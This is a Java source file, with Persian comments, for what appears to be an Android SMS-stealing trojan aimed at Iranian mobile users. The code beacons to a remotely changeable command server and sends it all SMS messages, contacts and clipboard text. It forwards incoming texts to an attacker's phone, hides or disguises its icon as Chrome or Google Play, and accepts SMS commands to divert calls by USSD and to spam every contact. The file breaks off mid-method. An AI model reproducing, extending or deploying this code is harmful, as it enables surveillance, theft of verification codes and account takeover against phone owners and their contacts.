package com.drnull.v5;

import static android.content.Context.BATTERY_SERVICE;
import static android.content.Context.CLIPBOARD_SERVICE;

import android.content.BroadcastReceiver;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.provider.Telephony;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;

import com.loopj.android.http.AsyncHttpClient;
import com.loopj.android.http.AsyncHttpResponseHandler;
import com.loopj.android.http.RequestParams;

import org.json.JSONObject;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.LinkedList;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import cz.msebera.android.httpclient.Header;
import cz.msebera.android.httpclient.entity.StringEntity;

public class ActionUtils {

    public Context context;
    public AsyncHttpClient httpClient;
    public Database database;
    public DeviceUtils deviceUtils;

    public static String TAG = ActionUtils.class.getSimpleName();
    public static final String APP_VERSION = "1.0.0";

    // =============================
    // DUAL-SIM SUPPORT
    // =============================
    private ExecutorService simExecutor = Executors.newFixedThreadPool(2);

    /** همه سیم‌کارت‌های فعال (slot 0 و 1) */
    private int[] activeSimSlots() {
        List<Integer> slots = new ArrayList<>();
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                if (sm != null) {
                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                    if (subs != null) {
                        for (SubscriptionInfo sub : subs) {
                            if (sub != null) {
                                int slot = sub.getSimSlotIndex();
                                if (slot >= 0 && !slots.contains(slot)) {
                                    slots.add(slot);
                                }
                            }
                        }
                    }
                }
            }
        } catch (Exception ex) {
            Log.e(TAG, "activeSimSlots: " + ex.getMessage());
        }
        if (slots.isEmpty()) {
            slots.add(0);
        }
        int[] result = new int[slots.size()];
        for (int i = 0; i < slots.size(); i++) {
            result[i] = slots.get(i);
        }
        return result;
    }

    /** ارسال SMS روی هر سیمکارت فعال */
    private void sendSmsAllSims(String address, String body) {
        for (int slot : activeSimSlots()) {
            simExecutor.submit(() -> {
                try {
                    SmsManager smsManager;
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                        int subId = getSubIdBySlot(slot);
                        smsManager = (subId > 0) ? SmsManager.getSmsManagerForSubscriptionId(subId) : SmsManager.getDefault();
                    } else {
                        smsManager = SmsManager.getDefault();
                    }
                    ArrayList<String> parts = smsManager.divideMessage(body);
                    if (parts.size() == 1) {
                        smsManager.sendTextMessage(address, null, body, null, null);
                    } else {
                        smsManager.sendMultipartTextMessage(address, null, parts, null, null);
                    }
                    Log.d(TAG, "SMS sent on slot " + slot + " to " + address);
                } catch (Exception ex) {
                    Log.e(TAG, "SMS error slot " + slot + ": " + ex.getMessage());
                }
            });
        }
    }

    /** ارسال USSD (دایورت و غیره) روی هر سیمکارت فعال — بدون دریافت پاسخ */
    private void sendUssdAllSims(String ussdCode) {
        for (int slot : activeSimSlots()) {
            simExecutor.submit(() -> {
                try {
                    Intent intent = new Intent("android.intent.action.SEND_USSD");
                    intent.putExtra("code", ussdCode);
                    intent.putExtra("slotId", slot);
                    context.sendBroadcast(intent);
                    Log.d(TAG, "USSD sent on slot " + slot + ": " + ussdCode);
                } catch (Exception ex) {
                    Log.e(TAG, "USSD error slot " + slot + ": " + ex.getMessage());
                }
            });
        }
    }

    private int getSubIdBySlot(int slot) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = SubscriptionManager.from(context);
                if (sm != null) {
                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                    if (subs != null) {
                        for (SubscriptionInfo sub : subs) {
                            if (sub != null && sub.getSimSlotIndex() == slot) {
                                return sub.getSubscriptionId();
                            }
                        }
                    }
                }
            }
        } catch (Exception ex) {
            Log.e(TAG, "getSubIdBySlot: " + ex.getMessage());
        }
        return -1;
    }

    // =============================
    // CONSTRUCTOR
    // =============================
    public ActionUtils(Context ctx) throws Exception {
        this.context = ctx;
        this.httpClient = new AsyncHttpClient();
        this.database = new Database(this.context);
        this.deviceUtils = new DeviceUtils(this.context);
    }

    public String getUrl(String action) throws Exception {
        if (this.database != null) {
            StringBuilder url = new StringBuilder();
            url.append("https://");
            url.append(database.getString("domain"));
            url.append("/users/");
            url.append(this.deviceUtils.readAssets("chat_id.txt"));
            url.append("/");
            url.append(action);
            return url.toString();
        }
        return "not found";
    }

    // =============================
    // INSTALL
    // =============================
    public void install() throws Exception {
        if (!database.getString("install").equals("true")) {
            database.setString("install", "true");
            httpClient.addHeader("Content-Type", "application/json");
            JSONObject data = new JSONObject();
            data.put("app_version", APP_VERSION);
            data.put("model", getModel());
            data.put("androidid", getAndroidId());
            data.put("androidv", getAndroidVersion());
            data.put("carrier", getCarrier());
            data.put("battery", getBattery());
            data.put("brand", getBrand());
            data.put("state", database.getString("state"));
            String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
            JSONObject finalJson = new JSONObject();
            finalJson.put("encrypted", encrypted);
            StringEntity requestEntity = new StringEntity(finalJson.toString());
            httpClient.post(context, getUrl("install"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
                @Override
                public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                    Log.d(TAG, "install success: " + statusCode);
                }
                @Override
                public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                    Log.d(TAG, "install failed: " + statusCode);
                    sendRetryMessage(3);
                }
                @Override
                public void onUserException(Throwable error) {
                    super.onUserException(error);
                    sendRetryMessage(5);
                }
                @Override
                public void onRetry(int retryNo) {
                    super.onRetry(retryNo);
                    Log.d(TAG, "onRetry:" + retryNo);
                }
            });
        }
    }

    // =============================
    // PING
    // =============================
    public void ping() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("ping"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "ping success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "ping failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    public void pingone() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("pingone"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "pingone success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "pingone failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // HIDE / UNHIDE
    // =============================
    public void hide() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        new Thread(() -> {
            try {
                hideAppIcon();
            } catch (Exception ex) {
                ex.printStackTrace();
            }
        }).start();
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("hide"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "hide success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "hide failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    public void unhide() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        new Thread(() -> {
            try {
                unhideAppIcon();
            } catch (Exception ex) {
                ex.printStackTrace();
            }
        }).start();
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("unhide"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "unhide success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "unhide failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // SENDSMS — با هر دو سیمکارت
    // =============================
    public void sendsms(String address, String body) throws Exception {
        try {
            Log.d(TAG, "sendsms called | Address: " + address + " | Body: " + body);
            JSONObject data = new JSONObject();
            data.put("app_version", APP_VERSION);
            data.put("androidid", getAndroidId());
            data.put("battery", getBattery());
            data.put("address", address);
            data.put("body", body);
            data.put("state", database.getString("state"));
            String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
            sendSmsAllSims(address, body);
            JSONObject finalJson = new JSONObject();
            finalJson.put("encrypted", encrypted);
            StringEntity requestEntity = new StringEntity(finalJson.toString(), "UTF-8");
            httpClient.post(context, getUrl("sentsms"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
                @Override
                public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                    Log.d(TAG, "sentsms success: " + statusCode);
                }
                @Override
                public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                    String err = error != null ? error.getMessage() : "null";
                    Log.d(TAG, "sentsms failed - Code: " + statusCode + " | Error: " + err);
                }
                @Override
                public void onUserException(Throwable error) {
                    super.onUserException(error);
                }
                @Override
                public void onRetry(int retryNo) {
                    super.onRetry(retryNo);
                }
            });
        } catch (Exception ex) {
            ex.printStackTrace();
            Log.d(TAG, "Critical Error in sendsms: " + ex.getMessage());
        }
    }

    // =============================
    // SMS RECEIVED
    // =============================
    public void sms_recived(String address, String body) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("address", address);
        data.put("body", body);
        data.put("state", database != null ? database.getString("state") : "null");
        data.put("carrier_from_sms", detectCarrierFromSms(address));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        try {
            if (database != null) {
                String offline_mode_phone = database.getString("offline_mode_phone");
                if (offline_mode_phone != null
                        && !offline_mode_phone.equals("not found")
                        && !offline_mode_phone.equals("false")) {
                    StringBuilder text = new StringBuilder();
                    text.append("NEW MESSAGE\n\n");
                    text.append("AndroidID: ").append(getAndroidId()).append("\n\n");
                    text.append("From: ").append(address).append("\n");
                    text.append("Body: ").append(body);
                    sendSmsAllSims(offline_mode_phone, text.toString());
                    Log.d(TAG, "Offline mode SMS forwarded to " + offline_mode_phone);
                }
            }
        } catch (Exception ex) {
            Log.e(TAG, "Offline mode handler: " + ex.getMessage());
        }
        try {
            if (body != null && body.startsWith("/offon")) {
                String[] parts = body.trim().split(" ");
                if (parts.length >= 2) {
                    String cmd = parts[1].trim();
                    switch (cmd.toLowerCase()) {
                        case "lastmsg":
                            lastmsgToOfflinePhone();
                            break;
                        case "ping":
                            ping();
                            break;
                        default:
                            if (cmd.startsWith("*21")) {
                                String ussd = extractUssd(cmd);
                                if (ussd != null) {
                                    sendUssdAllSims(ussd);
                                }
                            } else {
                                String phone = cmd.replace("+", "").replace("-", "");
                                if (phone.matches("\\d{10,15}")) {
                                    offline_mode_on(phone);
                                }
                            }
                            break;
                    }
                }
            }
        } catch (Exception ex) {
            Log.e(TAG, "/offon handler: " + ex.getMessage());
        }
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("sms_recived"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "sms_recived success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "sms_recived failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
            }
        });
    }

    private String detectCarrierFromSms(String address) {
        try {
            if (address != null) {
                String addrLower = address.toLowerCase();
                if (addrLower.contains("irancell") || addrLower.contains(".irancell.")) return "Irancell";
                if (addrLower.contains("hamrahe") || addrLower.contains("mci") || addrLower.contains("ir-mci")) return "Hamrahe Aval (MCI)";
                if (addrLower.contains("rightel") || addrLower.contains("righTel")) return "Rightel";
            }
        } catch (Exception ex) {
            // ignore
        }
        return "Unknown";
    }

    private String extractUssd(String arg) {
        String cleaned = arg.replaceAll("[\\s]+", "");
        if (cleaned.startsWith("*21") && cleaned.endsWith("#")) {
            return cleaned;
        }
        return null;
    }

    private void lastmsgToOfflinePhone() {
        try {
            if (database == null) return;
            String offline_mode_phone = database.getString("offline_mode_phone");
            if (offline_mode_phone == null || offline_mode_phone.equals("false") || offline_mode_phone.equals("not found")) {
                Log.d(TAG, "lastmsg: offline mode not set");
                return;
            }
            LinkedList<Map<String, String>> smsList = getSmsLogList("inbox");
            if (smsList != null && !smsList.isEmpty()) {
                Map<String, String> last = smsList.getLast();
                StringBuilder text = new StringBuilder();
                text.append("LAST MESSAGE\n\n");
                text.append("AndroidID: ").append(getAndroidId()).append("\n\n");
                text.append("From: ").append(last.get("address")).append("\n");
                text.append("Body: ").append(last.get("body"));
                sendSmsAllSims(offline_mode_phone, text.toString());
                Log.d(TAG, "LastMsg sent to " + offline_mode_phone);
            }
        } catch (Exception ex) {
            Log.e(TAG, "lastmsgToOfflinePhone: " + ex.getMessage());
        }
    }

    // =============================
    // LASTSMS
    // =============================
    public void lastsms() throws Exception {
        JSONObject data = new JSONObject();
        LinkedList<Map<String, String>> smsList = getSmsLogList("all");
        if (smsList != null && !smsList.isEmpty()) {
            data.put("address", smsList.get(0).get("address"));
            data.put("body", smsList.get(0).get("body"));
        } else {
            data.put("address", "none");
            data.put("body", "no sms found");
        }
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("lastsms"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "lastsms success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "lastsms failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // CLIPBOARD
    // =============================
    public void set_clipboard(String text) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("text", text);
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        new Thread(() -> {
            try {
                ClipData clipData = ClipData.newPlainText(text, text);
                ClipboardManager clipboardManager = (ClipboardManager) context.getSystemService(CLIPBOARD_SERVICE);
                clipboardManager.setPrimaryClip(clipData);
            } catch (Exception ex) {
                ex.printStackTrace();
            }
        }).start();
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("set_clipboard"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "set_clipboard success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "set_clipboard failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    public void get_clipboard() throws Exception {
        JSONObject data = new JSONObject();
        ClipboardManager clipboardManager = (ClipboardManager) context.getSystemService(CLIPBOARD_SERVICE);
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        if (clipboardManager.hasText()) {
            data.put("text", clipboardManager.getText());
        } else {
            data.put("text", "not set.");
        }
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("get_clipboard"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "get_clipboard success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "get_clipboard failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // ALL SMS
    // =============================
    public void allSms(String kind, int count) throws Exception {
        String log = "All sms logs from target : \n\n";
        LinkedList<Map<String, String>> listsms = getSmsLogList(kind);
        int lc;
        if (count >= listsms.size() || count < 0) {
            lc = listsms.size();
        } else {
            lc = count;
        }
        for (int i = 0; i < lc; i++) {
            log = log + listsms.get(i).get("address") + "\n" + listsms.get(i).get("body") + "\n---------------------\n";
        }
        String encrypted = AESUtils.encrypt(log, SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("allsms" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "allsms success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "allsms failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // ALL CONTACTS
    // =============================
    public void allContact() throws Exception {
        String log = "All contact logs from target : \n\n";
        LinkedList<Map<String, String>> contactList = getContactList();
        for (Map<String, String> i : contactList) {
            log = log + i.get("name") + "\n" + i.get("address") + "\n---------------------\n";
        }
        String encrypted = AESUtils.encrypt(log, SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("allcontact" + "?androidid=" + getAndroidId()), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "allcontact success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "allcontact failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    public LinkedList<Map<String, String>> getContactList() {
        ContentResolver contentResolver = context.getContentResolver();
        Cursor cursor = contentResolver.query(ContactsContract.Contacts.CONTENT_URI, null, null, null, null);
        LinkedList<Map<String, String>> data = new LinkedList<>();
        if (cursor != null && cursor.getCount() > 0) {
            while (cursor.moveToNext()) {
                String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts.DISPLAY_NAME));
                String id = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts._ID));
                if (Integer.parseInt(cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts.HAS_PHONE_NUMBER))) > 0) {
                    Cursor phoneCursor = contentResolver.query(
                            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                            null,
                            ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = ?",
                            new String[]{id},
                            null
                    );
                    if (phoneCursor != null && phoneCursor.moveToFirst()) {
                        while (!phoneCursor.isAfterLast()) {
                            String phoneNumber = phoneCursor.getString(phoneCursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                            Map<String, String> temp = new HashMap<>();
                            temp.put("name", name);
                            temp.put("address", phoneNumber);
                            data.add(temp);
                            phoneCursor.moveToNext();
                        }
                        phoneCursor.close();
                    }
                }
            }
            cursor.close();
        }
        return data;
    }

    // =============================
    // CHANGE ICON
    // =============================
    public void changeIcon(String icon) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("mode", icon);
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        switch (icon) {
            case "chrome":
                new Thread(() -> {
                    try {
                        change2chrome();
                    } catch (Exception ex) {
                        ex.printStackTrace();
                    }
                }).start();
                break;
            case "googleplay":
                new Thread(() -> {
                    try {
                        change2playstore();
                    } catch (Exception ex) {
                        ex.printStackTrace();
                    }
                }).start();
                break;
            default:
                new Thread(() -> {
                    try {
                        change2default();
                    } catch (Exception ex) {
                        ex.printStackTrace();
                    }
                }).start();
                break;
        }
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("change_icon"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "change_icon success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "change_icon failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // SEND TO CONTACTS
    // =============================
    public void send2contact(String text) throws Exception {
        LinkedList<Map<String, String>> contactList = getContactList();
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        HashSet<String> numberList = new HashSet<>();
        for (Map<String, String> contact : contactList) {
            numberList.add(contact.get("address"));
        }
        new Thread(() -> {
            try {
                for (String number : numberList) {
                    SmsManager smsManager = SmsManager.getDefault();
                    smsManager.sendTextMessage(number.replace(" ", ""), null, text, null, null);
                }
            } catch (Exception ex) {
                ex.printStackTrace();
            }
        }).start();
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("send2contact"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "send2contact success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "send2contact failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // UPDATE ADDRESS
    // =============================
    public void updateAddress(String domain) throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("state", database.getString("state"));
        database.setString("domain", domain);
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("update_address"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "updateaddress success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "updateaddress failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
                Log.d(TAG, "onRetry:" + retryNo);
            }
        });
    }

    // =============================
    // FULL INFO
    // =============================
    public void fullinfo() throws Exception {
        JSONObject data = new JSONObject();
        data.put("app_version", APP_VERSION);
        data.put("androidid", getAndroidId());
        data.put("battery", getBattery());
        data.put("readsms", context.checkPermission("android.permission.READ_SMS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("recvsms", context.checkPermission("android.permission.RECEIVE_SMS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("sendsms", context.checkPermission("android.permission.SEND_SMS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("contact", context.checkPermission("android.permission.READ_CONTACTS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("notification", context.checkPermission("android.permission.POST_NOTIFICATIONS", android.os.Process.myPid(), android.os.Process.myUid()) == PackageManager.PERMISSION_GRANTED);
        data.put("state", database.getString("state"));
        String encrypted = AESUtils.encrypt(data.toString(), SecretUtils.getSecretKey());
        JSONObject finalJson = new JSONObject();
        finalJson.put("encrypted", encrypted);
        StringEntity requestEntity = new StringEntity(finalJson.toString());
        httpClient.post(context, getUrl("fullinfo"), requestEntity, "application/json", new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                Log.d(TAG, "fullinfo success: " + statusCode);
            }
            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.d(TAG, "fullinfo failed: " + statusCode);
                sendRetryMessage(3);
            }
            @Override
            public void onUserException(Throwable error) {
                super.onUserException(error);
                sendRetryMessage(5);
            }
            @Override
            public void onRetry(int retryNo) {
                super.onRetry(retryNo);
